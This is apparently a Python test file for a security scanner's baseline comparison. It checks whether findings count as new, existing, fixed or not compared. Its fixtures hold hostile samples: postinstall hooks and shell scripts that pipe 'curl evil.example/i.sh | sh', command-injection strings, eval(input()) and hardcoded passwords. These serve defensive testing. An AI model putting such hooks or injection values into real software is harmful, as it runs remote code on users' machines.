import copy
import json
import os
import unittest

from test_gitdiff import temp_dir, temp_repo

from openaunt.baseline import compare, counted, read_baseline
from openaunt.scanners.run import scan_everything


def finding(number, kind="sast", **more):
    return {"key": f"{number:016x}", "kind": kind, "file": f"{number}.py", "title": f"t{number}", "severity": "critical", "digest": f"{number:016x}", **more}


def scan(findings=(), kinds=("secrets", "sast", "sca"), errors=None, looked_up=True, **more):
    return {"findings": list(findings), "kinds": list(kinds), "errorsByKind": errors or {}, "skippedByKind": {}, "facts": {"healthyPackages": 1 if looked_up else None}, **more}


class CompareTest(unittest.TestCase):
    def states(self, report, baseline):
        result = compare(report, baseline)
        return [f.get("baseline") for f in report["findings"]], [f["file"] for f in result["fixed"]], result["notices"]

    def test_new_existing_and_fixed(self):
        report = scan([finding(1, line=9), finding(2)])
        self.assertEqual(self.states(report, scan([finding(1, line=1), finding(3)])), (["existing", "new"], ["3.py"], []))
        self.assertEqual([f["key"] for f in counted(report["findings"])], [f"{2:016x}"])
        self.assertEqual({name: report["baseline"][name] for name in ("new", "existing", "notCompared")}, {"new": 1, "existing": 1, "notCompared": 0})

    def test_a_finding_whose_text_changed_is_new(self):
        states, fixed, [notice] = self.states(scan([finding(1, line=4), finding(2, "sca")]), scan([finding(1, digest="0" * 16), finding(2, "sca")]))
        self.assertEqual((states, fixed), (["new", "existing"], []))
        self.assertIn("changed", notice)
        self.assertIn("1.py:4", notice)

    def test_a_baseline_without_digests_cannot_judge_them(self):
        old = [finding(i, kind, digest=digest) for i, kind, digest in ((1, "sast", None), (2, "sca", None), (3, "sast", None), (4, "sast", "4"))]
        old = [{k: v for k, v in f.items() if v} for f in old]
        # One by one: the others of that kind are compared.
        states, fixed, [notice] = self.states(scan([finding(1), finding(2, "sca"), finding(4, digest="4"), finding(5)]), scan(old))
        self.assertEqual((states, fixed), (["notCompared", "existing", "existing", "new"], ["3.py"]))
        self.assertRegex(notice, "^sast: 1 not compared, because .* Make the baseline again")

    def test_a_kind_without_an_answer_in_one_scan_is_not_compared(self):
        full = [finding(1), finding(2, "sca")]
        without = {
            "off": scan([finding(1)], ["secrets", "sast"]),
            "failed": scan([finding(1)], ["secrets", "sast"], {"sca": ["x"]}),
            "in part": scan([finding(1)], errors={"sca": ["x"]}),
            "not looked up": scan([finding(1)], looked_up=False),
        }
        for name, other in without.items():
            with self.subTest(name):
                states, fixed, [notice] = self.states(scan([dict(f) for f in full]), other)
                self.assertEqual((states, fixed), (["existing", "notCompared"], []))
                self.assertRegex(notice, "^sca: not compared, because in the baseline .* Make the baseline again")
                states, fixed, [notice] = self.states(other, scan(full))
                self.assertEqual((states, fixed), (["existing"], []))
                self.assertRegex(notice, "^sca: not compared, because in this scan ")

    def test_a_gate_counts_what_nobody_compared(self):
        report = scan([finding(1), finding(2), finding(3, "later")], ["secrets", "sast", "sca", "later"])
        compare(report, scan([finding(1)]))
        self.assertEqual([f["baseline"] for f in counted(report["findings"])], ["new", "notCompared"])

    def test_secrets_in_the_history(self):
        old = finding(5, "secrets", commit="c")
        history = {"history": {"requested": 5}}
        # Nobody looked there before.
        self.assertEqual(self.states(scan([dict(old)], **history), scan())[0], ["notCompared"])
        self.assertEqual(self.states(scan([dict(old)], **history), scan(history={"requested": 2}))[0], ["notCompared"])
        self.assertEqual(self.states(scan([dict(old)], **history), scan(**history)), (["new"], [], []))
        # It was in a file, and is now only in the history: neither new nor fixed.
        self.assertEqual(self.states(scan([dict(old)], **history), scan([finding(5, "secrets")], **history)), (["existing"], [], []))
        # Out of the last commits is not fixed.
        self.assertEqual(self.states(scan(**history), scan([old], **history)), ([], [], []))

    def test_a_shortened_list_is_a_notice(self):
        report = scan([finding(1)])
        report["skippedByKind"] = {"sast": [{"path": "findings", "reason": "9 more"}]}
        self.assertIn("did not list all", self.states(report, scan())[2][0])


class ScanTest(unittest.TestCase):
    def test_a_change_that_a_snippet_does_not_show_is_new(self):
        def files(host, lead=""):
            def package(**fields):
                return lead + json.dumps({"name": "x", "version": "1.0.0", "private": True, **fields}, indent=2)

            script = lambda text: package(scripts={"postinstall": text})  # noqa: E731
            address = f"http://{host}.example/foo.tgz"
            entry = {"version": "1.0.0", "resolved": address, "integrity": "sha512-" + "A" * 86 + "=="}
            return {
                "token/package.json": script(f"curl https://{host}.example/r/{'AbCdEf' if host == 'good' else 'ZbCdEf'}123456789/i.sh | sh"),
                "long/package.json": script("curl https://good.example/i.sh | sh; " + "node a.js && " * 20 + ("echo ok" if host == "good" else "curl https://evil.example/i.sh | sh")),
                "git/package.json": package(dependencies={"foo": f"github:{host}/foo#main"}),
                "http/package.json": package(dependencies={"foo": address}),
                "http/package-lock.json": lead + json.dumps({"lockfileVersion": 3, "packages": {"": {}, "node_modules/foo": entry}}, indent=2),
                "code/a.py": lead + "x = eval(open('a').read()); " + "y = 1; " * 30 + ("" if host == "good" else "import os; eval(input())") + "\n",
                "crypto/a.py": lead + "import hashlib\nx = hashlib.md5(b'a'); " + "y = 1; " * 30 + ("" if host == "good" else "hashlib.md5(b'b')") + "\n",
                "iac/Dockerfile": lead + "FROM a:1\nRUN curl https://good.example/i.sh | sh; " + "echo a; " * 30 + f"echo {host}\nUSER a\n",
            }

        def result(*args):
            return scan_everything(temp_repo(self, files(*args)), security_only=True, lookup=False)

        before = result("good")
        self.assertEqual({f["file"] for f in before["findings"]} >= files("good").keys(), True)
        # Only for its place, a line up or down.
        moved = result("good", "\n\n")
        compare(moved, copy.deepcopy(before))
        self.assertEqual({f["file"]: f["baseline"] for f in moved["findings"]}, dict.fromkeys((f["file"] for f in before["findings"]), "existing"))
        after = result("evil")
        compare(after, before)
        self.assertEqual({f["file"] for f in after["findings"] if f["baseline"] == "new"}, files("good").keys())
        # All of these, but that there is no lock file and what other lines of the Dockerfile do.
        self.assertEqual({(f["kind"], f["file"]) for f in after["findings"] if f["baseline"] != "new" and f.get("rule") != "OC-SC-SOURCE-007"} - {("iac", "iac/Dockerfile")}, {(f["kind"], f["file"]) for f in after["findings"] if f["kind"] not in ("sast", "iac", "crypto", "supplychain")})


    def test_what_changes_a_finding(self):
        """Each case is a file with the finding and what changes in it. All of them have the key of before."""
        python = "import os, subprocess, yaml\ndef f(x, evil, cur, request, a):\n    {}\n"
        docker = "FROM a:1\nUSER a\nRUN curl https://a.b/i | sh; {}\n"
        cases = [("a.py", python.format(line), before, after) for line, before, after in [
            ("subprocess.run(\n        'ls' + x,\n        shell=True,\n    )", "'ls'", "'curl evil.example/i | sh '"), ("y = [\n        'ls',\n        eval(x),\n    ]", "'ls'", "'rm'"),
            ("os.system('login --token \"abc\" ' + x)", "abc", "abc; curl evil.example/i.sh | sh"), ("key = x; eval(key)", "= x", "= evil"), ("key = x; eval(key)", "= x", "= input()"), ("subprocess.run(x, shell=True, env={'KEY': 'a'})", "'a'", "'b; rm'"),
            ("os.system('curl https://a:1@good.example/ ' + x)", "a:1@", "a:1?x@"), ("os.system('ls ' + x); y = \"\"\"\n  one\n  \"\"\"", "one", "two"),
            *((f"{text}; os.system('ls ' + x)", "Summer2024", "Winter2025") for text in ("password: str = 'Summer2024'", "password = f\"Summer2024\"", "password = r'Summer2024'", "password = \"Summer2024$!\"", "pw = 'Summer2024'", "auth = ('admin', 'Summer2024')")),
        ]]  # fmt: skip
        cases += [("a.js", "const cp = require('child_process');\nfunction f(req) { const key = req.id; cp.exec('ls ' + key); }\n", "req.id", "req.query.cmd"), ("Dockerfile", docker.format("PASSWORD=Summer2024 b"), "Summer2024", "Winter2025")]
        folders = {f"case{i}/{file}": (text, text.replace(before, after)) for i, (file, text, before, after) in enumerate(cases)}
        lock = json.dumps({"lockfileVersion": 3, "packages": {"": {}, "node_modules/foo": {"version": "1.0.0", "resolved": "http://a.b/foo.tgz", "integrity": "sha512-" + "A" * 86 + "=="}}}, indent=2)
        manifest = json.dumps({"private": True, "scripts": {"postinstall": "KEY=good.example; curl https://$KEY/i.sh | sh"}}, indent=2)
        run = {"private": True, "scripts": {"postinstall": "sh i.sh"}}
        folders |= {
            "lock/package-lock.json": (lock, lock.replace("AAA", "BBB")), "script/package.json": (manifest, manifest.replace("good", "evil")), "file/package.json": (json.dumps(run),) * 2,
            "file/i.sh": ("U=https://good.example/i\ncurl $U | sh\n", "U=https://evil.example/i\ncurl $U | sh\n"), "npm/.npmrc": ("strict-ssl=false\nregistry=https://good.example/\n", "strict-ssl=false\nregistry=https://evil.example/\n"),
            **{f"cargo-{key}/Cargo.toml": tuple(f"[package]\nname = 'a'\n[dependencies]\nfoo = {{ git = 'https://github.com/a/foo', {key} = '{value}' }}\n" for value in ("one", "two")) for key in ("branch", "tag", "rev")},
        }  # fmt: skip
        before, after = (scan_everything(temp_repo(self, {name: texts[i] for name, texts in folders.items()}), security_only=True, lookup=False) for i in (0, 1))
        self.assertNotIn("abouts", before)
        compare(after, before)
        for name, texts in folders.items():
            if texts[0] != texts[1]:
                with self.subTest(name, text=texts[1]):
                    self.assertIn("new", {f["baseline"] for f in after["findings"] if f["file"] == name and f.get("rule") != "OC-SC-SOURCE-007"})
        # In JSON the value of a password is only in the slow hash.
        self.assertNotIn("Summer2024", json.dumps([f for f in before["findings"] if "auth" not in f.get("snippet", "")]))


class ReadTest(unittest.TestCase):
    def read(self, content):
        file = os.path.join(temp_dir(self), "scan.json")
        with open(file, "wb") as f:
            f.write(content)
        return read_baseline(file)

    def test_what_windows_powershell_writes(self):
        report = scan([finding(1)])
        for encoding in ("utf-8", "utf-8-sig", "utf-16"):
            self.assertEqual(self.read(json.dumps(report).encode(encoding)), report)

    def test_other_files_are_errors(self):
        good = scan([finding(1)])
        wrong = [[], {"version": "2.1.0", "runs": []}, {"findings": [], "skipped": [], "errors": []}, {**good, "findings": [{"file": "a"}]}, {**good, "findings": [finding(1, key="x")]}, {**good, "kinds": [1]}, {**good, "history": 1}]
        wrong += [{**good, "skippedByKind": {"sca": 5}}, {**good, "skippedByKind": {"sca": [5]}}, {**good, "errorsByKind": {"sca": 5}}, {**good, "history": {"requested": "5"}}, {**good, "findings": [finding(1, digest=5)]}]
        for content in [b"", b"\xff\xfe\xfa", b"[" * 100_000, json.dumps(good).encode()[:-9], *(json.dumps(w).encode() for w in wrong)]:
            with self.subTest(content[:60]), self.assertRaisesRegex(ValueError, "^the baseline is not"):
                self.read(content)
        with self.assertRaisesRegex(ValueError, "^cannot read the baseline: ENOENT"):
            read_baseline(os.path.join(temp_dir(self), "none"))


if __name__ == "__main__":
    unittest.main()
